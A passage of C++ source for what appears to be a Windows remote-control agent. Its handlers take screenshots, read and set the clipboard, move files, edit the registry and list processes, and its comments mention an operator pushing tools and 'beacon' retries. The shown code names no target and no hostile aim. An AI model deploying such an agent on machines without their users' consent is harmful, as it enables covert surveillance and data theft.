#include "commands.hpp"

// winsock2 before windows.h: mingw's iptypes.h only declares
// IP_ADAPTER_ADDRESSES / GAA_FLAG_* when _WINSOCK2API_ is already defined.
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <iphlpapi.h>
#include <tlhelp32.h>
#include <winternl.h>
#include <shellapi.h>
#include <objbase.h>
// propidl.h supplies PROPID, which mingw's gdiplus headers assume is in scope.
#include <propidl.h>
#include <gdiplus.h>

#include <algorithm>
#include <cctype>
#include <chrono>
#include <cmath>
#include <cstddef>
#include <cstdio>
#include <cstring>
#include <cwctype>
#include <filesystem>
#include <map>
#include <set>
#include <string>
#include <vector>

#include "crypto.hpp"
#include "exec.hpp"
#include "scan.hpp"
#include "sysinfo.hpp"
#include "winutil.hpp"

namespace rc {

namespace {

using nlohmann::json;
namespace fs = std::filesystem;

CommandResult ok_text(const std::string& s) {
  CommandResult r;
  r.output = s;
  return r;
}

CommandResult ok_bin(const std::string& raw) {
  CommandResult r;
  r.b64 = true;
  r.output = b64_encode(raw);
  return r;
}

CommandResult fail(const std::string& e) {
  CommandResult r;
  r.ok = false;
  r.error = e;
  return r;
}

std::string win_err(const char* what) {
  return std::string(what) + " failed: " + std::to_string(GetLastError());
}

std::string filetime_str(const FILETIME& ft) {
  SYSTEMTIME st{};
  FILETIME local{};
  FileTimeToLocalFileTime(&ft, &local);
  FileTimeToSystemTime(&local, &st);
  char buf[40];
  snprintf(buf, sizeof(buf), "%04d-%02d-%02d %02d:%02d", st.wYear, st.wMonth, st.wDay,
           st.wHour, st.wMinute);
  return buf;
}

bool looks_binary(const std::string& s) {
  const size_t n = std::min<size_t>(s.size(), 4096);
  for (size_t i = 0; i < n; ++i) {
    if (s[i] == '\0') return true;
  }
  return false;
}

bool read_chunk(const std::wstring& path, int64_t offset, size_t len, std::string& out,
                std::string& err) {
  HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                         nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
  if (h == INVALID_HANDLE_VALUE) {
    err = win_err("CreateFile");
    return false;
  }
  LARGE_INTEGER li{};
  li.QuadPart = offset;
  if (!SetFilePointerEx(h, li, nullptr, FILE_BEGIN)) {
    CloseHandle(h);
    err = win_err("SetFilePointerEx");
    return false;
  }
  out.resize(len);
  DWORD got = 0;
  const BOOL ok = ReadFile(h, out.data(), static_cast<DWORD>(len), &got, nullptr);
  CloseHandle(h);
  if (!ok) {
    err = win_err("ReadFile");
    return false;
  }
  out.resize(got);
  return true;
}

bool file_size(const std::wstring& path, int64_t& size, std::string& err) {
  WIN32_FILE_ATTRIBUTE_DATA data{};
  if (!GetFileAttributesExW(path.c_str(), GetFileExInfoStandard, &data)) {
    err = win_err("GetFileAttributesEx");
    return false;
  }
  size = (static_cast<int64_t>(data.nFileSizeHigh) << 32) | data.nFileSizeLow;
  return true;
}

std::string proc_user_from(HANDLE p) {
  if (!p) return "";
  std::string out;
  HANDLE tok = nullptr;
  if (OpenProcessToken(p, TOKEN_QUERY, &tok)) {
    DWORD len = 0;
    GetTokenInformation(tok, TokenUser, nullptr, 0, &len);
    if (len > 0) {
      std::vector<BYTE> buf(len);
      if (GetTokenInformation(tok, TokenUser, buf.data(), len, &len)) {
        auto* tu = reinterpret_cast<TOKEN_USER*>(buf.data());
        wchar_t name[256] = {0};
        wchar_t domain[256] = {0};
        DWORD name_len = 256;
        DWORD domain_len = 256;
        SID_NAME_USE use;
        if (LookupAccountSidW(nullptr, tu->User.Sid, name, &name_len, domain, &domain_len,
                              &use)) {
          std::wstring account(domain, domain_len);
          account += L"\\";
          account.append(name, name_len);
          while (!account.empty() && account.back() == L'\0') account.pop_back();
          out = wide_to_utf8(account);
        }
      }
    }
    CloseHandle(tok);
  }
  return out;
}

HKEY hive_from(const std::string& s) {
  if (s == "HKLM" || s == "HKEY_LOCAL_MACHINE") return HKEY_LOCAL_MACHINE;
  if (s == "HKCU" || s == "HKEY_CURRENT_USER") return HKEY_CURRENT_USER;
  if (s == "HKU" || s == "HKEY_USERS") return HKEY_USERS;
  if (s == "HKCR" || s == "HKEY_CLASSES_ROOT") return HKEY_CLASSES_ROOT;
  return nullptr;
}

std::string reg_type_name(DWORD type) {
  switch (type) {
    case REG_SZ:
      return "REG_SZ";
    case REG_EXPAND_SZ:
      return "REG_EXPAND_SZ";
    case REG_DWORD:
      return "REG_DWORD";
    case REG_QWORD:
      return "REG_QWORD";
    case REG_BINARY:
      return "REG_BINARY";
    case REG_MULTI_SZ:
      return "REG_MULTI_SZ";
    default:
      return "REG_" + std::to_string(type);
  }
}

std::string reg_data_to_string(const std::vector<BYTE>& data, DWORD type) {
  if (type == REG_SZ || type == REG_EXPAND_SZ || type == REG_MULTI_SZ) {
    const std::wstring w(reinterpret_cast<const wchar_t*>(data.data()),
                         data.size() / sizeof(wchar_t));
    std::string out = wide_to_utf8(w);
    while (!out.empty() && out.back() == '\0') out.pop_back();
    return out;
  }
  if (type == REG_DWORD && data.size() >= 4) {
    DWORD v = 0;
    std::memcpy(&v, data.data(), 4);
    return std::to_string(v);
  }
  if (type == REG_QWORD && data.size() >= 8) {
    ULONGLONG v = 0;
    std::memcpy(&v, data.data(), 8);
    return std::to_string(v);
  }
  std::string out;
  for (const BYTE b : data) {
    char buf[4];
    snprintf(buf, sizeof(buf), "%02x", b);
    out += buf;
  }
  return out;
}

bool encoder_clsid(const wchar_t* mime, CLSID& clsid) {
  UINT num = 0;
  UINT size = 0;
  Gdiplus::GetImageEncodersSize(&num, &size);
  if (size == 0) return false;
  std::vector<BYTE> buf(size);
  auto* codecs = reinterpret_cast<Gdiplus::ImageCodecInfo*>(buf.data());
  if (Gdiplus::GetImageEncoders(num, size, codecs) != Gdiplus::Ok) return false;
  for (UINT i = 0; i < num; ++i) {
    if (wcscmp(codecs[i].MimeType, mime) == 0) {
      clsid = codecs[i].Clsid;
      return true;
    }
  }
  return false;
}

std::string hicon_png_b64(HICON icon) {
  if (!icon) return "";
  IStream* stream = nullptr;
  if (CreateStreamOnHGlobal(nullptr, TRUE, &stream) != S_OK) return "";
  std::string out;
  Gdiplus::Bitmap* bmp = Gdiplus::Bitmap::FromHICON(icon);
  if (bmp) {
    CLSID clsid{};
    if (encoder_clsid(L"image/png", clsid) &&
        bmp->Save(stream, &clsid, nullptr) == Gdiplus::Ok) {
      STATSTG stat{};
      if (stream->Stat(&stat, STATFLAG_NONAME) == S_OK && stat.cbSize.QuadPart > 0 &&
          stat.cbSize.QuadPart < 1024 * 1024) {
        LARGE_INTEGER zero{};
        stream->Seek(zero, STREAM_SEEK_SET, nullptr);
        std::string raw(static_cast<size_t>(stat.cbSize.QuadPart), '\0');
        ULONG read = 0;
        if (stream->Read(raw.data(), static_cast<ULONG>(raw.size()), &read) == S_OK) {
          raw.resize(read);
          out = b64_encode(raw);
        }
      }
    }
    delete bmp;
  }
  stream->Release();
  return out;
}

// 16x16 shell icon as PNG base64. `path` is the on-disk image when the process
// could be opened; without it the generic icon for the extension is used.
std::string extract_icon_b64(const std::wstring& path, bool believe_path) {
  SHFILEINFOW sfi{};
  DWORD flags = SHGFI_ICON | SHGFI_SMALLICON;
  if (!believe_path) flags |= SHGFI_USEFILEATTRIBUTES;
  const DWORD_PTR r = SHGetFileInfoW(path.c_str(), believe_path ? 0 : FILE_ATTRIBUTE_NORMAL, &sfi,
                                     sizeof(sfi), flags);
  if (r == 0 || !sfi.hIcon) return "";
  std::string b64 = hicon_png_b64(sfi.hIcon);
  DestroyIcon(sfi.hIcon);
  return b64;
}

std::wstring lower_wide(std::wstring s) {
  for (auto& c : s) c = static_cast<wchar_t>(std::towlower(c));
  return s;
}

// Icons are cached per executable name across `ps` calls; only the names seen
// in the current snapshot are attached to a result.
std::map<std::wstring, std::string> g_icon_cache;

const std::string& icon_for(const std::string& name, const std::wstring& full_path) {
  const std::wstring key = lower_wide(utf8_to_wide(name));
  auto it = g_icon_cache.find(key);
  if (it != g_icon_cache.end()) return it->second;
  std::string b64;
  if (!full_path.empty()) b64 = extract_icon_b64(full_path, true);
  if (b64.empty()) b64 = extract_icon_b64(utf8_to_wide(name), false);
  return g_icon_cache.emplace(key, std::move(b64)).first->second;
}

struct MonitorRect {
  int x = 0;
  int y = 0;
  int w = 0;
  int h = 0;
  bool primary = false;
  std::string name;
};

BOOL CALLBACK collect_monitor(HMONITOR hmon, HDC, LPRECT, LPARAM lparam) {
  auto* out = reinterpret_cast<std::vector<MonitorRect>*>(lparam);
  MONITORINFOEXW info{};
  info.cbSize = sizeof(info);
  if (!GetMonitorInfoW(hmon, &info)) return TRUE;
  MonitorRect m;
  m.x = info.rcMonitor.left;
  m.y = info.rcMonitor.top;
  m.w = info.rcMonitor.right - info.rcMonitor.left;
  m.h = info.rcMonitor.bottom - info.rcMonitor.top;
  if (m.w <= 0 || m.h <= 0) return TRUE;
  m.primary = (info.dwFlags & MONITORINFOF_PRIMARY) != 0;
  m.name = wide_to_utf8(info.szDevice);
  out->push_back(std::move(m));
  return TRUE;
}

// Sorted left-to-right, top-to-bottom so the index returned by `monitors`
// selects the same physical display inside `screenshot`.
std::vector<MonitorRect> enumerate_monitors() {
  std::vector<MonitorRect> out;
  EnumDisplayMonitors(nullptr, nullptr, collect_monitor, reinterpret_cast<LPARAM>(&out));
  std::stable_sort(out.begin(), out.end(), [](const MonitorRect& a, const MonitorRect& b) {
    if (a.x != b.x) return a.x < b.x;
    if (a.y != b.y) return a.y < b.y;
    return a.name < b.name;
  });
  return out;
}

CommandResult cmd_monitors() {
  const auto monitors = enumerate_monitors();
  json out = json::array();
  for (size_t i = 0; i < monitors.size(); ++i) {
    const auto& m = monitors[i];
    out.push_back({{"index", i},
                   {"name", m.name},
                   {"primary", m.primary},
                   {"x", m.x},
                   {"y", m.y},
                   {"width", m.w},
                   {"height", m.h}});
  }
  return ok_text(out.dump());
}

CommandResult cmd_screenshot(int monitor_index) {
  int x = GetSystemMetrics(SM_XVIRTUALSCREEN);
  int y = GetSystemMetrics(SM_YVIRTUALSCREEN);
  int w = GetSystemMetrics(SM_CXVIRTUALSCREEN);
  int h = GetSystemMetrics(SM_CYVIRTUALSCREEN);
  if (monitor_index >= 0) {
    const auto monitors = enumerate_monitors();
    if (monitor_index >= static_cast<int>(monitors.size())) {
      return fail("monitor " + std::to_string(monitor_index) + " out of range (" +
                  std::to_string(monitors.size()) + " displays)");
    }
    const auto& m = monitors[static_cast<size_t>(monitor_index)];
    x = m.x;
    y = m.y;
    w = m.w;
    h = m.h;
  }
  if (w <= 0 || h <= 0) return fail("screen bounds unavailable");

  Gdiplus::GdiplusStartupInput input;
  ULONG_PTR token = 0;
  if (Gdiplus::GdiplusStartup(&token, &input, nullptr) != Gdiplus::Ok) {
    return fail("GdiplusStartup failed");
  }

  CommandResult result;
  HDC screen = GetDC(nullptr);
  HDC mem = CreateCompatibleDC(screen);
  HBITMAP bmp = CreateCompatibleBitmap(screen, w, h);
  HGDIOBJ old = SelectObject(mem, bmp);

  bool captured = false;
  if (BitBlt(mem, 0, 0, w, h, screen, x, y, SRCCOPY)) {
    Gdiplus::Bitmap image(bmp, nullptr);
    IStream* stream = nullptr;
    if (CreateStreamOnHGlobal(nullptr, TRUE, &stream) == S_OK) {
      CLSID clsid{};
      if (encoder_clsid(L"image/jpeg", clsid) &&
          image.Save(stream, &clsid, nullptr) == Gdiplus::Ok) {
        STATSTG stat{};
        if (stream->Stat(&stat, STATFLAG_NONAME) == S_OK) {
          LARGE_INTEGER zero{};
          stream->Seek(zero, STREAM_SEEK_SET, nullptr);
          std::string raw(static_cast<size_t>(stat.cbSize.QuadPart), '\0');
          ULONG read = 0;
          if (stream->Read(raw.data(), static_cast<ULONG>(raw.size()), &read) == S_OK) {
            raw.resize(read);
            result = ok_bin(raw);
            captured = true;
          }
        }
      }
      stream->Release();
    }
  }

  SelectObject(mem, old);
  DeleteObject(bmp);
  DeleteDC(mem);
  ReleaseDC(nullptr, screen);
  Gdiplus::GdiplusShutdown(token);

  if (!captured) return fail("screen capture failed");
  return result;
}

CommandResult cmd_clipboard_get() {
  if (!OpenClipboard(nullptr)) return fail(win_err("OpenClipboard"));
  std::string out;
  HANDLE data = GetClipboardData(CF_UNICODETEXT);
  if (data) {
    auto* text = static_cast<const wchar_t*>(GlobalLock(data));
    if (text) {
      out = wide_to_utf8(text);
      GlobalUnlock(data);
    }
  }
  CloseClipboard();
  return ok_text(out);
}

CommandResult cmd_clipboard_set(const std::string& value) {
  if (!OpenClipboard(nullptr)) return fail(win_err("OpenClipboard"));
  EmptyClipboard();
  const std::wstring wide = utf8_to_wide(value);
  const size_t bytes = (wide.size() + 1) * sizeof(wchar_t);
  HGLOBAL mem = GlobalAlloc(GMEM_MOVEABLE, bytes);
  if (!mem) {
    CloseClipboard();
    return fail(win_err("GlobalAlloc"));
  }
  auto* dst = static_cast<wchar_t*>(GlobalLock(mem));
  if (!dst) {
    GlobalFree(mem);
    CloseClipboard();
    return fail(win_err("GlobalLock"));
  }
  std::memcpy(dst, wide.c_str(), bytes);
  GlobalUnlock(mem);
  if (!SetClipboardData(CF_UNICODETEXT, mem)) {
    GlobalFree(mem);
    CloseClipboard();
    return fail(win_err("SetClipboardData"));
  }
  CloseClipboard();
  return ok_text("clipboard updated (" + std::to_string(wide.size()) + " chars)");
}

CommandResult cmd_ls(const std::string& path) {
  std::wstring pattern = utf8_to_wide(path.empty() ? "." : path);
  if (pattern.back() != L'\\' && pattern.back() != L'/') pattern += L'\\';
  pattern += L'*';

  WIN32_FIND_DATAW fd{};
  HANDLE h = FindFirstFileW(pattern.c_str(), &fd);
  if (h == INVALID_HANDLE_VALUE) return fail(win_err("FindFirstFile"));

  std::string out;
  int count = 0;
  do {
    if (++count > 5000) {
      out += "... truncated at 5000 entries\n";
      break;
    }
    const bool dir = (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) != 0;
    const ULONGLONG size =
        (static_cast<ULONGLONG>(fd.nFileSizeHigh) << 32) | fd.nFileSizeLow;
    out += dir ? "d " : "f ";
    out += filetime_str(fd.ftLastWriteTime);
    out += "\t" + std::to_string(dir ? 0 : size);
    out += "\t" + wide_to_utf8(fd.cFileName) + "\n";
  } while (FindNextFileW(h, &fd));
  FindClose(h);
  return ok_text(out.empty() ? "<empty>\n" : out);
}

std::wstring full_path_w(const std::wstring& in) {
  DWORD need = GetFullPathNameW(in.c_str(), 0, nullptr, nullptr);
  if (need == 0) return in;
  std::wstring out(need, L'\0');
  const DWORD n = GetFullPathNameW(in.c_str(), need, out.data(), nullptr);
  if (n == 0 || n >= need) return in;
  out.resize(n);
  while (out.size() > 3 && (out.back() == L'\\' || out.back() == L'/')) out.pop_back();
  return out;
}

std::wstring parent_path_w(const std::wstring& p) {
  if (p.size() <= 3) return p;
  size_t end = p.size();
  while (end > 0 && (p[end - 1] == L'\\' || p[end - 1] == L'/')) --end;
  const size_t slash = p.find_last_of(L"\\/", end == 0 ? 0 : end - 1);
  if (slash == std::wstring::npos) return p;
  if (slash == 2 && p.size() > 1 && p[1] == L':') return p.substr(0, 3);
  return p.substr(0, slash);
}

std::string lower_ascii(std::string s) {
  std::transform(s.begin(), s.end(), s.begin(),
                 [](unsigned char c) { return static_cast<char>(std::tolower(c)); });
  return s;
}

constexpr size_t kMaxDirEntries = 5000;

// Structured listing for the panel file manager. Unlike "ls" this never fails
// on an empty directory and carries epoch-millisecond timestamps.
CommandResult cmd_ls_json(const std::string& path) {
  const std::wstring full = full_path_w(utf8_to_wide(path.empty() ? "." : path));
  std::wstring pattern = full;
  if (!pattern.empty() && pattern.back() != L'\\' && pattern.back() != L'/') {
    pattern += L'\\';
  }
  pattern += L'*';

  struct Entry {
    std::string name;
    bool dir = false;
    bool hidden = false;
    uint64_t size = 0;
    int64_t mtime = 0;
  };
  std::vector<Entry> entries;

  WIN32_FIND_DATAW fd{};
  HANDLE h = FindFirstFileW(pattern.c_str(), &fd);
  if (h == INVALID_HANDLE_VALUE) {
    if (GetLastError() != ERROR_FILE_NOT_FOUND) return fail(win_err("FindFirstFile"));
  } else {
    do {
      const std::wstring name(fd.cFileName);
      if (name == L"." || name == L"..") continue;
      Entry e;
      e.name = wide_to_utf8(name);
      e.dir = (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) != 0;
      e.hidden =
          (fd.dwFileAttributes & (FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM)) != 0;
      e.size = e.dir ? 0
                     : ((static_cast<uint64_t>(fd.nFileSizeHigh) << 32) |
                        static_cast<uint64_t>(fd.nFileSizeLow));
      ULARGE_INTEGER ft{};
      ft.LowPart = fd.ftLastWriteTime.dwLowDateTime;
      ft.HighPart = fd.ftLastWriteTime.dwHighDateTime;
      e.mtime = ft.QuadPart >= 116444736000000000ULL
                    ? static_cast<int64_t>((ft.QuadPart - 116444736000000000ULL) / 10000)
                    : 0;
      entries.push_back(std::move(e));
    } while (FindNextFileW(h, &fd));
    FindClose(h);
  }

  std::sort(entries.begin(), entries.end(), [](const Entry& a, const Entry& b) {
    if (a.dir != b.dir) return a.dir;
    const std::string la = lower_ascii(a.name);
    const std::string lb = lower_ascii(b.name);
    if (la != lb) return la < lb;
    return a.name < b.name;
  });

  const size_t total = entries.size();
  const bool truncated = total > kMaxDirEntries;
  if (truncated) entries.resize(kMaxDirEntries);

  json out;
  out["path"] = wide_to_utf8(full);
  out["parent"] = wide_to_utf8(parent_path_w(full));
  out["total"] = total;
  out["truncated"] = truncated;
  out["entries"] = json::array();
  for (const auto& e : entries) {
    out["entries"].push_back({{"name", e.name},
                              {"dir", e.dir},
                              {"size", e.size},
                              {"mtime", e.mtime},
                              {"hidden", e.hidden}});
  }
  return ok_text(out.dump());
}

constexpr int64_t kMaxPushTotal = 64LL * 1024 * 1024;
constexpr size_t kMaxPushChunkB64 = 900 * 1024;

// One chunk of an operator-driven tool push. Chunks land at explicit offsets so
// they are idempotent if a beacon is retried; the final chunk truncates the
// file at the declared total and re-reads it from disk to verify the sha256.
CommandResult cmd_push(const json& args) {
  const std::wstring path = utf8_to_wide(args.value("path", ""));
  if (path.empty()) return fail("path required");
  const int64_t offset = args.value("offset", static_cast<int64_t>(-1));
  const int64_t total = args.value("total", static_cast<int64_t>(-1));
  const bool final = args.value("final", false);
  const std::string b64 = args.value("data", "");
  const std::string expect = args.value("sha256", "");
  if (offset < 0 || total <= 0 || total > kMaxPushTotal) {
    return fail("offset/total out of range");
  }
  if (b64.empty() || b64.size() > kMaxPushChunkB64) {
    return fail("chunk data missing or too large");
  }

  const auto raw = b64_decode(b64);
  if (raw.empty()) return fail("invalid base64 chunk");
  if (offset > total || static_cast<int64_t>(raw.size()) > total - offset) {
    return fail("chunk overruns declared total");
  }
  if (final && offset + static_cast<int64_t>(raw.size()) != total) {
    return fail("final chunk does not end at total");
  }
  if (final && expect.size() != 64) return fail("final chunk requires sha256");

  std::error_code ec;
  const fs::path parent = fs::path(path).parent_path();
  if (!parent.empty()) {
    fs::create_directories(parent, ec);
    if (ec) return fail("create_directories: " + ec.message());
  }

  HANDLE h = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr,
                         offset == 0 ? CREATE_ALWAYS : OPEN_ALWAYS,
                         FILE_ATTRIBUTE_NORMAL, nullptr);
  if (h == INVALID_HANDLE_VALUE) return fail(win_err("CreateFile"));

  LARGE_INTEGER li{};
  li.QuadPart = offset;
  if (!SetFilePointerEx(h, li, nullptr, FILE_BEGIN)) {
    const std::string e = win_err("SetFilePointerEx");
    CloseHandle(h);
    return fail(e);
  }
  size_t done = 0;
  while (done < raw.size()) {
    const DWORD want = static_cast<DWORD>(std::min<size_t>(64 * 1024, raw.size() - done));
    DWORD wrote = 0;
    if (!WriteFile(h, raw.data() + done, want, &wrote, nullptr) || wrote == 0) {
      const std::string e = win_err("WriteFile");
      CloseHandle(h);
      return fail(e);
    }
    done += wrote;
  }
  if (final) {
    LARGE_INTEGER pos{};
    pos.QuadPart = total;
    if (!SetFilePointerEx(h, pos, nullptr, FILE_BEGIN) || !SetEndOfFile(h)) {
      const std::string e = win_err("SetEndOfFile");
      CloseHandle(h);
      return fail(e);
    }
  }
  CloseHandle(h);

  if (!final) {
    return ok_text("chunk " + std::to_string(offset) + "+" + std::to_string(raw.size()) +
                   "/" + std::to_string(total));
  }

  int64_t ondisk = 0;
  std::string err;
  if (!file_size(path, ondisk, err)) return fail(err);
  if (ondisk != total) {
    return fail("size mismatch after write: " + std::to_string(ondisk) + " != " +
                std::to_string(total));
  }
  std::string whole;
  if (!read_chunk(path, 0, static_cast<size_t>(total), whole, err)) return fail(err);
  if (static_cast<int64_t>(whole.size()) != total) {
    return fail("short read while verifying");
  }
  const std::string got = sha256_hex(whole);
  if (got != expect) return fail("sha256 mismatch: got " + got + " expected " + expect);
  return ok_text("verified " + got + " " + std::to_string(total) + " bytes -> " +
                 args.value("path", ""));
}

CommandResult cmd_cat(const json& args) {
  const std::wstring path = utf8_to_wide(args.value("path", ""));
  if (path.empty()) return fail("path required");
  const int64_t offset = args.value("offset", static_cast<int64_t>(0));
  const size_t max = static_cast<size_t>(args.value("max", 1024 * 1024));

  std::string data;
  std::string err;
  if (!read_chunk(path, offset, max, data, err)) return fail(err);
  if (looks_binary(data)) return ok_bin(data);
  return ok_text(data);
}

CommandResult cmd_download(const json& args) {
  const std::wstring path = utf8_to_wide(args.value("path", ""));
  if (path.empty()) return fail("path required");
  const int64_t offset = args.value("offset", static_cast<int64_t>(0));
  const size_t len = static_cast<size_t>(args.value("len", 512 * 1024));

  int64_t total = 0;
  std::string err;
  if (!file_size(path, total, err)) return fail(err);
  if (offset >= total) return fail("offset is past end of file");

  const int64_t remaining = total - offset;
  const size_t want =
      static_cast<size_t>(std::min<int64_t>(static_cast<int64_t>(len), remaining));

  std::string data;
  if (!read_chunk(path, offset, want, data, err)) return fail(err);
  return ok_bin(data);
}

CommandResult cmd_upload(const json& args) {
  const std::wstring path = utf8_to_wide(args.value("path", ""));
  if (path.empty()) return fail("path required");
  const std::string b64 = args.value("data", "");
  const auto raw = b64_decode(b64);
  if (raw.empty() && !b64.empty()) return fail("invalid base64 data");
  const int64_t offset = args.value("offset", static_cast<int64_t>(0));
  const bool append = args.value("append", 0) != 0;

  if (offset == 0 && !append) {
    std::error_code ec;
    const fs::path parent = fs::path(path).parent_path();
    if (!parent.empty()) {
      fs::create_directories(parent, ec);
      if (ec) return fail("create_directories: " + ec.message());
    }
  }

  const DWORD disposition = (offset == 0 && !append) ? CREATE_ALWAYS : OPEN_ALWAYS;
  HANDLE h = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr, disposition,
                         FILE_ATTRIBUTE_NORMAL, nullptr);
  if (h == INVALID_HANDLE_VALUE) return fail(win_err("CreateFile"));

  LARGE_INTEGER li{};
  li.QuadPart = append ? 0 : offset;
  SetFilePointerEx(h, li, nullptr, append ? FILE_END : FILE_BEGIN);

  DWORD written = 0;
  const BOOL ok = WriteFile(h, raw.data(), static_cast<DWORD>(raw.size()), &written,
                            nullptr);
  CloseHandle(h);
  if (!ok) return fail(win_err("WriteFile"));
  return ok_text("wrote " + std::to_string(written) + " bytes to " +
                 args.value("path", ""));
}

CommandResult cmd_reg(const json& args) {
  const std::string op = args.value("op", "");
  HKEY hive = hive_from(args.value("hive", ""));
  if (!hive) return fail("unknown hive");
  const std::wstring key = utf8_to_wide(args.value("key", ""));
  if (key.empty()) return fail("key required");
  const std::wstring value = utf8_to_wide(args.value("value", ""));

  if (op == "query") {
    HKEY hk = nullptr;
    if (RegOpenKeyExW(hive, key.c_str(), 0, KEY_READ, &hk) != ERROR_SUCCESS) {
      return fail(win_err("RegOpenKeyEx"));
    }
    std::string out;
    if (value.empty()) {
      DWORD index = 0;
      wchar_t name[512];
      BYTE data[4096];
      for (;;) {
        DWORD name_len = 512;
        DWORD data_len = sizeof(data);
        DWORD type = 0;
        const LSTATUS st = RegEnumValueW(hk, index++, name, &name_len, nullptr, &type,
                                         data, &data_len);
        if (st == ERROR_NO_MORE_ITEMS) break;
        if (st != ERROR_SUCCESS) break;
        std::vector<BYTE> buf(data, data + data_len);
        out += wide_to_utf8(std::wstring(name, name_len)) + "  [" + reg_type_name(type) +
               "]  " + reg_data_to_string(buf, type) + "\n";
      }
    } else {
      BYTE data[8192];
      DWORD data_len = sizeof(data);
      DWORD type = 0;
      if (RegQueryValueExW(hk, value.c_str(), nullptr, &type, data, &data_len) !=
          ERROR_SUCCESS) {
        RegCloseKey(hk);
        return fail(win_err("RegQueryValueEx"));
      }
      std::vector<BYTE> buf(data, data + data_len);
      out = reg_type_name(type) + "  " + reg_data_to_string(buf, type) + "\n";
    }
    RegCloseKey(hk);
    return ok_text(out);
  }

  if (op == "set") {
    HKEY hk = nullptr;
    if (RegCreateKeyExW(hive, key.c_str(), 0, nullptr, 0, KEY_SET_VALUE, nullptr, &hk,
                        nullptr) != ERROR_SUCCESS) {
      return fail(win_err("RegCreateKeyEx"));
    }
    const std::string kind = args.value("kind", "string");
    const std::string data = args.value("data", "");
    LSTATUS st = ERROR_SUCCESS;
    if (kind == "dword") {
      DWORD v = 0;
      try {
        v = static_cast<DWORD>(std::stoul(data));
      } catch (...) {
        RegCloseKey(hk);
        return fail("dword data is not a number");
      }
      st = RegSetValueExW(hk, value.c_str(), 0, REG_DWORD,
                          reinterpret_cast<const BYTE*>(&v), sizeof(v));
    } else if (kind == "qword") {
      ULONGLONG v = 0;
      try {
        v = std::stoull(data);
      } catch (...) {
        RegCloseKey(hk);
        return fail("qword data is not a number");
      }
      st = RegSetValueExW(hk, value.c_str(), 0, REG_QWORD,
                          reinterpret_cast<const BYTE*>(&v), sizeof(v));
    } else {
      const std::wstring wide = utf8_to_wide(data);
      st = RegSetValueExW(hk, value.c_str(), 0, REG_SZ,
                          reinterpret_cast<const BYTE*>(wide.c_str()),
                          static_cast<DWORD>((wide.size() + 1) * sizeof(wchar_t)));
    }
    RegCloseKey(hk);
    if (st != ERROR_SUCCESS) return fail(win_err("RegSetValueEx"));
    return ok_text("value set");
  }

  if (op == "delete") {
    if (value.empty()) {
      const LSTATUS st = RegDeleteKeyW(hive, key.c_str());
      if (st != ERROR_SUCCESS) return fail(win_err("RegDeleteKey"));
    } else {
      HKEY hk = nullptr;
      if (RegOpenKeyExW(hive, key.c_str(), 0, KEY_SET_VALUE, &hk) != ERROR_SUCCESS) {
        return fail(win_err("RegOpenKeyEx"));
      }
      const LSTATUS st = RegDeleteValueW(hk, value.c_str());
      RegCloseKey(hk);
      if (st != ERROR_SUCCESS) return fail(win_err("RegDeleteValue"));
    }
    return ok_text("deleted");
  }

  return fail("unsupported reg op");
}

struct SysProc {
  DWORD pid = 0;
  DWORD ppid = 0;
  std::wstring name;
  uint64_t cpu_100ns = 0;
  size_t working_set = 0;
  std::string status;
};

// Thread states from NtQuerySystemInformation: 1 Ready, 2 Running, 3 Standby,
// 5 Wait, 6 Transition. Wait reasons 5 (Suspended) and 12 (WrSuspended) mark a
// suspended thread.
std::string thread_status(const SYSTEM_THREAD_INFORMATION* th, ULONG count) {
  if (count == 0) return "unknown";
  bool all_suspended = true;
  bool active = false;
  for (ULONG i = 0; i < count; ++i) {
    const ULONG state = th[i].ThreadState;
    const ULONG reason = th[i].WaitReason;
    const bool suspended = state == 5 && (reason == 5 || reason == 12);
    if (!suspended) all_suspended = false;
    if (state == 1 || state == 2 || state == 6) active = true;
  }
  if (all_suspended) return "suspended";
  if (active) return "running";
  return "sleeping";
}

// Native x64 SYSTEM_PROCESS_INFORMATION prefix. mingw's winternl.h struct is a
// legacy subset that omits the six I/O transfer counters ahead of IoCounters,
// so its IoCounters offset (0xd0) sits 0x30 short of the real one (0x100) and
// the thread array that follows is at 0x130. Fields up to PrivatePageCount
// happen to land at native offsets; the tail must be laid out by hand.
struct SpiNative {
  ULONG NextEntryOffset;
  ULONG NumberOfThreads;
  LARGE_INTEGER Reserved0[3];
  LARGE_INTEGER CreateTime;
  LARGE_INTEGER UserTime;
  LARGE_INTEGER KernelTime;
  UNICODE_STRING ImageName;
  KPRIORITY BasePriority;
  HANDLE UniqueProcessId;
  HANDLE InheritedFromUniqueProcessId;
  ULONG HandleCount;
  ULONG SessionId;
  ULONG_PTR UniqueProcessKey;
  SIZE_T PeakVirtualSize;
  SIZE_T VirtualSize;
  ULONG PageFaultCount;
  SIZE_T PeakWorkingSetSize;
  SIZE_T WorkingSetSize;
  SIZE_T QuotaPeakPagedPoolUsage;
  SIZE_T QuotaPagedPoolUsage;
  SIZE_T QuotaPeakNonPagedPoolUsage;
  SIZE_T QuotaNonPagedPoolUsage;
  SIZE_T PagefileUsage;
  SIZE_T PeakPagefileUsage;
  SIZE_T PrivatePageCount;
  LARGE_INTEGER IoTransferCounters[6];
  IO_COUNTERS IoCounters;
  // SYSTEM_THREAD_INFORMATION Threads[NumberOfThreads] follows immediately.
};
static_assert(offsetof(SpiNative, ImageName) == 0x38, "SPI layout drift");
static_assert(offsetof(SpiNative, UniqueProcessId) == 0x50, "SPI layout drift");
static_assert(offsetof(SpiNative, WorkingSetSize) == 0x90, "SPI layout drift");
static_assert(sizeof(SpiNative) == 0x130, "SPI layout drift");

// One SystemProcessInformation pass: per-process CPU time, working set, image
// name and thread-derived status.
bool query_system_procs(std::vector<SysProc>& out, std::string& err) {
  ULONG size = 1u << 20;
  std::vector<BYTE> buf;
  NTSTATUS st = 0;
  ULONG ret = 0;
  for (int attempt = 0; attempt < 10; ++attempt) {
    buf.assign(size, 0);
    ret = 0;
    st = NtQuerySystemInformation(SystemProcessInformation, buf.data(),
                                  static_cast<ULONG>(buf.size()), &ret);
